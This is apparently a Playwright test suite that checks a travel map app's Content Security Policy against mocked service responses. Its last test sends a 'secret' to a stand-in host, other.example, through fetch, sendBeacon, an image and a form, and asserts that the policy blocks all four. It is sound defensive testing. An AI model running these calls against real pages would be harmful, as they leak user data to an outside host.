import { readdirSync, readFileSync } from 'node:fs'
import { extname, join } from 'node:path'
import { expect, test, type Page, type Route } from '@playwright/test'
import { strToU8, zipSync } from 'fflate'
import { build } from 'vite'

// These tests run the built app with the headers from firebase.json. Each answer
// is made up, so no request leaves this computer. The browser applies the policy
// before it asks for the answer.

const APP = 'https://tabiki.example'
const SAMPLE_DIR = 'tests/fixtures/portugal-sample'
const PIXEL = Buffer.from(
  'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==',
  'base64',
)
const TYPES: Readonly<Record<string, string>> = {
  '.html': 'text/html',
  '.js': 'text/javascript',
  '.css': 'text/css',
  '.wasm': 'application/wasm',
  '.svg': 'image/svg+xml',
  '.webmanifest': 'application/manifest+json',
}
// The app calls these services only with a key.
const MADE_UP_KEYS = {
  VITE_FSQ_API_KEY: 'made-up',
  VITE_ORS_API_KEY: 'made-up',
  VITE_MAPILLARY_TOKEN: 'made-up',
}

interface HeaderRule {
  readonly source: string
  readonly headers: readonly { readonly key: string; readonly value: string }[]
}

const { hosting } = JSON.parse(readFileSync('firebase.json', 'utf8')) as {
  hosting: { headers: readonly HeaderRule[] }
}
const HEADERS = Object.fromEntries(
  hosting.headers
    .filter((rule) => rule.source === '**')
    .flatMap((rule) => rule.headers.map(({ key, value }) => [key, value])),
)

let site = ''

test.use({ serviceWorkers: 'block' })
// The first test loads the whole app, the database and the map.
test.describe.configure({ timeout: 60_000 })

test.beforeAll(async ({}, testInfo) => {
  test.setTimeout(120_000)
  site = testInfo.outputPath('site')
  const before = { ...process.env }
  Object.assign(process.env, MADE_UP_KEYS)
  try {
    await build({ logLevel: 'silent', build: { outDir: site } })
  } finally {
    for (const key of Object.keys(MADE_UP_KEYS)) {
      if (before[key] === undefined) delete process.env[key]
      else process.env[key] = before[key]
    }
  }
})

function serveApp(route: Route): Promise<void> {
  const { pathname } = new URL(route.request().url())
  const file = extname(pathname) ? pathname : '/index.html'
  try {
    return route.fulfill({
      headers: { ...HEADERS, 'Content-Type': TYPES[extname(file)] ?? '' },
      body: readFileSync(join(site, file)),
    })
  } catch {
    return route.fulfill({ status: 404 })
  }
}

const MUSEUM = { name: 'Made-up Museum', lat: 38.72, lng: -9.14 }

/** One made-up answer for each service that the app uses. */
const ANSWERS: Readonly<Record<string, (url: URL) => unknown>> = {
  'tiles.openfreemap.org': ({ pathname }) =>
    pathname.startsWith('/styles/')
      ? {
          version: 8,
          sources: {
            planet: {
              type: 'vector',
              url: 'https://tiles.openfreemap.org/planet',
            },
          },
          layers: [
            {
              id: 'water',
              type: 'fill',
              source: 'planet',
              'source-layer': 'water',
            },
          ],
        }
      : { tiles: ['https://tiles.openfreemap.org/planet/{z}/{x}/{y}.pbf'] },
  'overpass-api.de': () => ({
    elements: [
      {
        type: 'node',
        id: 1,
        lat: MUSEUM.lat,
        lon: MUSEUM.lng,
        tags: { name: MUSEUM.name, tourism: 'museum' },
      },
    ],
  }),
  'api.openrouteservice.org': () => ({
    features: [
      {
        geometry: {
          type: 'LineString',
          coordinates: [
            [-9.14, 38.72],
            [-9.15, 38.71],
          ],
        },
        properties: { summary: { distance: 900, duration: 600 } },
      },
    ],
  }),
  'api.foursquare.com': ({ pathname }) =>
    pathname.endsWith('/tips')
      ? []
      : {
          results: [
            {
              fsq_id: 'made-up',
              name: MUSEUM.name,
              geocodes: {
                main: { latitude: MUSEUM.lat, longitude: MUSEUM.lng },
              },
              categories: [{ id: 1, name: 'Museum' }],
              photos: [
                {
                  prefix: 'https://fastly.4sqi.net/img/general/',
                  suffix: '/museum.jpg',
                },
              ],
            },
          ],
        },
  'graph.mapillary.com': () => ({ data: [] }),
  'api.frankfurter.dev': () => [{ base: 'EUR', quote: 'SGD', rate: 1.4 }],
}

interface Traffic {
  readonly asked: Set<string>
  readonly blocked: string[]
}

async function openSite(page: Page): Promise<Traffic> {
  const traffic: Traffic = { asked: new Set(), blocked: [] }
  page.on('console', (message) => {
    if (message.text().includes('Content Security Policy')) {
      traffic.blocked.push(message.text())
    }
  })
  await page.route(/^https:/, (route) => {
    const url = new URL(route.request().url())
    if (url.origin === APP) return serveApp(route)
    traffic.asked.add(url.hostname)
    const headers = { 'Access-Control-Allow-Origin': '*' }
    if (route.request().resourceType() === 'image') {
      return route.fulfill({ headers, contentType: 'image/png', body: PIXEL })
    }
    const answer = ANSWERS[url.hostname]
    if (!answer || url.pathname.endsWith('.pbf')) {
      return route.fulfill({ status: 404, headers })
    }
    return route.fulfill({
      headers: { ...headers, 'Access-Control-Allow-Headers': '*' },
      json: answer(url),
    })
  })
  return traffic
}

async function importSample(page: Page): Promise<void> {
  const files = readdirSync(SAMPLE_DIR).map((name) => [
    name,
    strToU8(readFileSync(join(SAMPLE_DIR, name), 'utf8')),
  ])
  await page.goto(`${APP}/import`)
  await page.getByRole('button', { name: /^upload$/i }).click()
  await page.locator('input[type=file]').setInputFiles({
    name: 'portugal-sample.zip',
    mimeType: 'application/zip',
    buffer: Buffer.from(
      zipSync(Object.fromEntries(files) as Record<string, Uint8Array>),
    ),
  })
  // The page also holds a disabled button with a similar name.
  for (const name of [/^next/i, /^import/i]) {
    await page.getByRole('button', { name, disabled: false }).last().click()
  }
  await page.waitForURL(/\/trips\/portugal/)
}

test('the policy lets the app use its services', async ({ page }) => {
  const { asked, blocked } = await openSite(page)
  await page.setViewportSize({ width: 1280, height: 1400 })
  await importSample(page)

  await test.step('the map and the routes', async () => {
    await expect.poll(() => [...asked]).toContain('tiles.openfreemap.org')
    await expect.poll(() => [...asked]).toContain('api.openrouteservice.org')
  })

  await test.step('the street photos', async () => {
    await page.getByTestId('map-layer-control-pill').click()
    await page.getByTestId('map-layer-control-street-toggle').click()
    await expect.poll(() => [...asked]).toContain('graph.mapillary.com')
  })

  await test.step('a place search and its photo', async () => {
    const tools = page.getByTestId('map-layer-control')
    await tools.getByTestId('map-layer-control-category').selectOption('sights')
    await tools.getByTestId('map-layer-control-search-submit').click()
    await tools.getByRole('button', { name: /Made-up Museum/ }).click()
    const photo = page.locator('img[src^="https://fastly.4sqi.net/"]')
    await expect(photo).toBeVisible()
    await expect
      .poll(() => photo.evaluate((img: HTMLImageElement) => img.naturalWidth))
      .toBe(1)
    expect([...asked]).toEqual(
      expect.arrayContaining(['overpass-api.de', 'api.foursquare.com']),
    )
  })

  await test.step('the addresses that no screen asks for in this test', async () => {
    const answers = await page.evaluate(async () => {
      const load = (src: string) =>
        new Promise((resolve) => {
          const image = new Image()
          image.onload = () => resolve('loaded')
          image.onerror = () => resolve('blocked')
          image.src = src
        })
      const ask = (url: string) =>
        fetch(url).then(
          () => 'loaded',
          () => 'blocked',
        )
      return Promise.all([
        load('https://scontent-sin1-1.xx.fbcdn.net/street.jpg'),
        ask('https://api.frankfurter.dev/v2/rates?base=EUR'),
        ask('https://firestore.googleapis.com/v1/projects/demo'),
        ask('https://identitytoolkit.googleapis.com/v1/accounts'),
        ask('https://securetoken.googleapis.com/v1/token'),
      ])
    })
    expect(answers).toEqual(Array(5).fill('loaded'))
  })

  expect(blocked).toEqual([])
})

test('the policy stops data to any other address', async ({ page }) => {
  const { asked } = await openSite(page)
  await page.goto(APP)

  const stopped = await page.evaluate(async () => {
    const found: string[] = []
    document.addEventListener('securitypolicyviolation', (event) => {
      found.push(event.effectiveDirective)
    })
    const secret = 'https://other.example/?secret=1'
    await fetch(secret).catch(() => undefined)
    navigator.sendBeacon(secret)
    new Image().src = secret
    const form = document.createElement('form')
    form.action = secret
    form.method = 'post'
    form.target = '_blank'
    document.body.append(form)
    form.submit()
    await new Promise((resolve) => setTimeout(resolve, 500))
    return found
  })

  expect(new Set(stopped)).toEqual(
    new Set(['connect-src', 'img-src', 'form-action']),
  )
  expect([...asked]).not.toContain('other.example')
})
